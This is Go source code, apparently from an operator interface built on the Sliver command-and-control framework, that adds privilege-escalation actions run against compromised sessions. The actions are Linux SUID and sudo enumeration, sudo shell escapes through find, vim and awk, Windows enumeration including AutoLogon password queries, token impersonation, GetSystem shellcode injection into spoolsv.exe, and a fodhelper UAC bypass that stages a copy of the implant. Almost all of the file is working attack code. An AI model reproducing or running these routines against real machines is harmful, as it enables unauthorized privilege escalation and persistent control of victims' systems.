package app

import (
	"fmt"
	"strings"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

// ─── Privilege Escalation Scripts ─────────────────────────────────────────────

// ScriptPrivescCheck runs common privilege escalation checks on the target.
func (a *App) ScriptPrivescCheck(sessionID string) ScriptResult {
	a.audit.log("script-privesc-check", sessionID, "")

	checks := []string{
		"echo '=== Current User ===' && id",
		"echo '=== Sudo Permissions ===' && sudo -l 2>/dev/null || echo 'no sudo'",
		"echo '=== SUID Binaries ===' && find / -perm -u=s -type f 2>/dev/null | head -20",
		"echo '=== Writable /etc/crontab ===' && ls -la /etc/crontab 2>/dev/null",
		"echo '=== World-writable dirs ===' && find / -writable -type d 2>/dev/null | grep -v proc | head -10",
	}

	fullCmd := strings.Join(checks, " ; ")
	output, ferr := a.executeShellCmd(sessionID, fullCmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: output}
}

// ScriptSudoExploit attempts sudo-based privilege escalation.
func (a *App) ScriptSudoExploit(sessionID, method string) ScriptResult {
	a.audit.log("script-sudo-exploit", sessionID, method)

	var cmd string
	switch method {
	case "find":
		cmd = "sudo find / -exec /bin/bash -p \\; -quit"
	case "vim":
		cmd = "sudo vim -c ':!/bin/bash' -c ':q!'"
	case "awk":
		cmd = "sudo awk 'BEGIN {system(\"/bin/bash\")}'"
	default:
		return ScriptResult{Error: fmt.Sprintf(a.uiText("unknown method: %s (use: find, vim, awk)", "未知方法：%s（可用：find、vim、awk）"), method)}
	}

	output, ferr := a.executeShellCmd(sessionID, cmd+" -c 'id && whoami'")
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("Attempted: %s\nOutput: %s", "已尝试：%s\n输出：%s"), cmd, output)}
}

// ─── Windows Privilege Escalation ─────────────────────────────────────────────

// ScriptWinPrivescCheck enumerates common Windows privesc vectors.
func (a *App) ScriptWinPrivescCheck(sessionID string) ScriptResult {
	a.audit.log("script-win-privesc", sessionID, "")
	checks := []string{
		`echo === WHOAMI === & whoami /priv`,
		`echo === AlwaysInstallElevated === & reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul & reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul`,
		`echo === Unquoted Service Paths === & wmic service get name,pathname,startmode 2>nul | findstr /i /v "C:\Windows" | findstr /i /v """`,
		`echo === Weak Service Permissions === & sc query state= all 2>nul | findstr SERVICE_NAME`,
		`echo === AutoLogon === & reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword 2>nul`,
		`echo === Scheduled Tasks === & schtasks /query /fo LIST /v 2>nul | findstr /i "Task To Run\|Run As User"`,
	}
	cmd := strings.Join(checks, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: output}
}

// ScriptTokenImpersonate lists available tokens and attempts impersonation.
func (a *App) ScriptTokenImpersonate(sessionID, targetUser string) ScriptResult {
	a.audit.log("script-token-impersonate", sessionID, targetUser)
	// Uses Sliver's built-in impersonate RPC
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	if targetUser == "" {
		// List available tokens via whoami + process list
		output, ferr := a.executeShellCmd(sessionID, `whoami /all & echo === PROCESSES === & tasklist /V 2>nul`)
		if ferr != nil {
			return ScriptResult{Error: ferr.Error(), Output: output}
		}
		return ScriptResult{Success: true, Output: a.uiText("Token info:\n", "令牌信息：\n") + output}
	}
	_, err = client.RPC.Impersonate(a.ctx, &sliverpb.ImpersonateReq{
		Username: targetUser,
		Request:  &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("impersonate failed: %v", "模拟令牌失败：%v"), err)}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("[+] Impersonating %s", "[+] 正在模拟 %s"), targetUser)}
}

// ScriptGetSystem attempts SYSTEM escalation.
// Uses profileConfig() to resolve the profile name into a full ImplantConfig.
func (a *App) ScriptGetSystem(sessionID, profile string) ScriptResult {
	a.audit.log("script-getsystem", sessionID, profile)
	if profile == "" {
		return ScriptResult{Error: a.uiText("Provide a profile name (a saved implant profile)", "请提供配置名称（已保存的植入体配置）")}
	}
	cfg, err := a.profileConfig(profile)
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("profile lookup failed: %v", "配置查询失败：%v"), err)}
	}
	prepareInjectionConfig(cfg)
	if warn := a.checkProfileListener(profile); warn != "" {
		return ScriptResult{Error: warn}
	}
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	_, err = client.RPC.GetSystem(a.ctx, &clientpb.GetSystemReq{
		HostingProcess: "spoolsv.exe",
		Config:         cfg,
		Request:        &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("getsystem failed: %v", "GetSystem 失败：%v"), err)}
	}
	a.UpdateKillChain("privesc")
	if sess, e := a.requireSession(sessionID); e == nil {
		a.AddIOC(sess.Hostname, "file", "spoolsv.exe (injected)", "GetSystem shellcode injection")
	}
	return ScriptResult{Success: true, Output: a.uiText("[+] GetSystem requested. Watch for new SYSTEM session.", "[+] 已请求 GetSystem，请关注新的 SYSTEM 会话。")}
}

// ScriptUACBypass attempts UAC bypass via fodhelper/eventvwr.
// Auto-stages the current session's binary to the target path if not present.
func (a *App) ScriptUACBypass(sessionID, beaconPath string) ScriptResult {
	a.audit.log("script-uac-bypass", sessionID, beaconPath)
	if beaconPath == "" {
		beaconPath = `C:\Windows\Temp\svc.exe`
	}
	sess, serr := a.requireSession(sessionID)
	if serr != nil {
		return ScriptResult{Error: serr.Error()}
	}
	// Auto-stage: copy the current implant binary to the target path
	if !a.targetFileExists(sessionID, beaconPath) {
		copyCmd := fmt.Sprintf(`powershell -Command "Copy-Item -Path (Get-Process -Id $PID).Path -Destination '%s' -Force"`, beaconPath)
		if _, err := a.executeShellCmd(sessionID, copyCmd); err != nil || !a.targetFileExists(sessionID, beaconPath) {
			return ScriptResult{Error: fmt.Sprintf(a.uiText("no beacon staged at %s — run 'spawn <os> <arch> <profile>' first to stage an implant, then retry UAC Bypass.", "%s 上没有已投放的信标 — 请先运行 'spawn <os> <arch> <profile>' 投放植入体，然后重试 UAC Bypass。"), beaconPath)}
		}
	}
	cmds := []string{
		`echo === Trying fodhelper bypass === `,
		fmt.Sprintf(`reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "%s" /f`, beaconPath),
		`reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /t REG_SZ /d "" /f`,
		`start fodhelper.exe`,
		`ping -n 4 127.0.0.1 >nul 2>&1`,
		`reg delete "HKCU\Software\Classes\ms-settings" /f 2>nul`,
	}
	cmd := strings.Join(cmds, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	a.UpdateKillChain("privesc")
	a.AddIOC(sess.Hostname, "regkey", `HKCU\Software\Classes\ms-settings\Shell\Open\command`, "UAC bypass fodhelper (cleaned)")
	a.AddIOC(sess.Hostname, "file", beaconPath, "Staged implant for UAC bypass")
	return ScriptResult{Success: true, Output: output}
}
